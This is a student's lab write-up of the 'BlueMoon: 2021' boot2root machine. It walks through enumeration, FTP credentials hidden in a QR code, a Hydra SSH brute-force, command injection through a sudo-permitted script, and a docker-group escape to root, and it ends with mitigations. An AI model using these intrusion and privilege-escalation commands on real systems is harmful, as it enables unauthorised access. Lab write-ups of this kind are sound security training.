Penetration Testing Lab Write-Up
Boot2Root Walkthrough: “BlueMoon: 2021”
Name : Yusra Amirah binti Mohd Arifin 

1. Machine 2 — “BlueMoon: 2021”

Role 	IP 
Attacker (Kali)	192.168.56.102
Target(Bluemoon)	192.168.56.104 

Network : VitualBox host-only adapter, 192.168.56.0/24
1.1 Reconnaissance
A fresh netdiscover sweep and a full ping sweep of the /24 identified 192.168.56.104 as a new live host.

<img width="969" height="344" alt="image" src="https://github.com/user-attachments/assets/5ddd453a-814d-477a-aaa4-f0bd7027111c" />

<img width="969" height="278" alt="image" src="https://github.com/user-attachments/assets/8a93d19c-b4aa-40a5-ba25-c4a12c1210e9" />

A version/script scan followed by a full-port scan (-p-) identified three open services: FTP (vsftpd 3.0.3), SSH (OpenSSH 7.9p1) and HTTP (Apache 2.4.38 / Debian), with the page title “BlueMoon:2021”.

1.2 Scanning

<img width="969" height="473" alt="image" src="https://github.com/user-attachments/assets/9eaf7c2f-cb02-4027-96e1-a319f40970b4" />


<img width="969" height="431" alt="image" src="https://github.com/user-attachments/assets/27b50319-602d-4c46-87f0-a41d1accaf52" />


3.2 Web Directory Enumeration

<img width="969" height="398" alt="image" src="https://github.com/user-attachments/assets/e58f83e0-dc56-4d51-a4d7-1909f187f857" />


<img width="865" height="866" alt="image" src="https://github.com/user-attachments/assets/519d0106-6573-4343-a238-4277a7c268fc" />


<img width="969" height="425" alt="image" src="https://github.com/user-attachments/assets/0c0053ba-bf18-4284-803f-2b05f410e306" />


A broader gobuster scan with a larger wordlist surfaced a hidden path, /hidden_text, returning a “under maintenance” placeholder page — a dead end on its own, but it confirmed the app was still exposing undocumented paths worth checking.



<img width="969" height="773" alt="image" src="https://github.com/user-attachments/assets/10be3cc3-e38d-4124-a135-aff41ce96039" />


<img width="969" height="533" alt="image" src="https://github.com/user-attachments/assets/594c6f8e-a32d-4272-b03c-4263fb395f78" />


3.3 Credential Disclosure via QR Code

The page also embedded a QR code. Decoding it revealed an FTP connection script, which discloses a working FTP username and password in plaintext:



<img width="952" height="760" alt="image" src="https://github.com/user-attachments/assets/b060e4fc-66c7-481a-adf5-7f664e981e7d" />


<img width="969" height="650" alt="image" src="https://github.com/user-attachments/assets/2801fca1-d274-453f-88cd-7709041e4b7d" />

information.txt is addressed directly to the user “robin” and warns about a weak password, pointing at p_lists.txt as the candidate password list to brute-force against:


<img width="945" height="469" alt="image" src="https://github.com/user-attachments/assets/f7cef8d4-a019-4a68-aa0e-11f713362204" />




<img width="969" height="664" alt="image" src="https://github.com/user-attachments/assets/fd6688d2-f974-4f09-afb9-2fc81b2aea29" />

#!/bin/bash  HOST=ip USER=userftp PASSWORD=ftpp@ssword  ftp -inv $HOST user $USER $PASSWORD bye EOF


3.4 FTP Access & Loot

Using the disclosed credentials (userftp / ftpp@ssword) against the FTP service on 192.168.56.104 returned two files: information.txt and p_lists.txt. Both were pulled down with mget.


<img width="969" height="796" alt="image" src="https://github.com/user-attachments/assets/56a75187-8c43-4058-9836-6daddf89d3a8" />


Hello robin ...! I'm Already Told You About Your Password Weakness. I will give a Password list. you May Choose Anyone of The Password.


3.5 SSH Credential Brute-Force (Hydra)

The 28-entry password list was used to brute-force SSH for the known username robin. Hydra recovered a valid password on the first pass.


<img width="969" height="939" alt="image" src="https://github.com/user-attachments/assets/787afafd-2da4-42fa-a260-99f9b45b2510" />


3.6 User Flag

Logging in as robin over SSH with the cracked password exposes the user's home directory, containing the first flag and a project directory with a script (feedback.sh) used for privilege escalation in the next stage.


<img width="721" height="417" alt="image" src="https://github.com/user-attachments/assets/640bf755-efec-4a8d-a669-fa2243b5bc55" />

[22][ssh] host: 192.168.56.104   login: robin   password: k4rv3ndh4nh4ck3r
robin@BlueMoon:~$ ls * user1.txt  project: feedback.sh  robin@BlueMoon:~$ cat user1.txt You Gained User-1 Flag  ⟹ Fl4g{u5er1r34ch3d5ucc355fully}
User flag: Fl4g{u5er1r34ch3d5ucc355fully}


3.7 Privilege Escalation – Sudo Misconfiguration

Checking robin's sudo rights revealed a passwordless rule allowing feedback.sh to be run as the user jerry:


<img width="969" height="294" alt="image" src="https://github.com/user-attachments/assets/89b1240b-1cbd-462e-b0b9-f7333765ecd0" />


<img width="1025" height="390" alt="image" src="https://github.com/user-attachments/assets/39d5dc78-3f19-43ca-977b-992ddf3cd999" />


robin@BlueMoon:~$ sudo -l 
User robin may run the following commands on bluemoon:     
     (jerry) NOPASSWD: /home/robin/project/feedback.sh
     

feedback.sh prompts for free-text “feedback” and passes it straight to a shell without sanitisation — a classic command-injection flaw. Supplying /bin/bash as the “feedback” spawns an interactive shell running as jerry instead of printing feedback:

robin@BlueMoon:~$ sudo -u jerry /home/robin/project/feedback.sh 
Enter You FeedBack About This Target Machine : /bin/bash  
whoami 
jerry 
id 
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)


3.8 Privilege Escalation – Docker Group to Root

jerry's group membership includes docker. Membership in the docker group is effectively equivalent to root on the host, because a container can be launched with the host's entire filesystem bind-mounted in and then chroot'ed into — giving an unrestricted root shell on the real machine. An alpine image was already present locally and was used for this:

jerry$ docker images REPOSITORY   TAG      IMAGE ID       CREATED       SIZE alpine       latest   28f6e2705743   5 years ago   5.61MB  jerry$ docker run -v /:/mnt --rm -it alpine chroot /mnt sh # whoami root # id uid=0(root) gid=0(root) groups=0(root),...,27(sudo)

3.9 Root Flag


<img width="969" height="110" alt="image" src="https://github.com/user-attachments/assets/797cfdfc-b311-4217-b421-a1f0382c156e" />


<img width="430" height="312" alt="image" src="https://github.com/user-attachments/assets/86730f6a-c3cb-4446-a67e-039cf5ef09cf" />

# cd root # cat root.txt  ⟹ Congratulations ⟸  You Reached Root ...!  Root-Flag     
Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}
Root flag: Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}


4. Mitigations
a) Never expose credentials via steganography/QR codes or in web-accessible files — treat this as a secrets-management failure, not an obfuscation win.
b) Enforce strong, unique passwords and rate-limit / lock out SSH authentication to resist brute-force.
c) Avoid passing user input directly to a shell (as in feedback.sh); validate/sanitise or avoid shell invocation entirely.
d)	Avoid passwordless sudo rules for scripts that accept any form of user input.
e) Treat docker group membership as root-equivalent; restrict it to fully trusted accounts and consider rootless Docker or group removal where not required.
f) For Machine 1: remove the unauthenticated phpbash.php web shell and phpinfo.php from the production web root, and secure or remove the referenced /backup path.
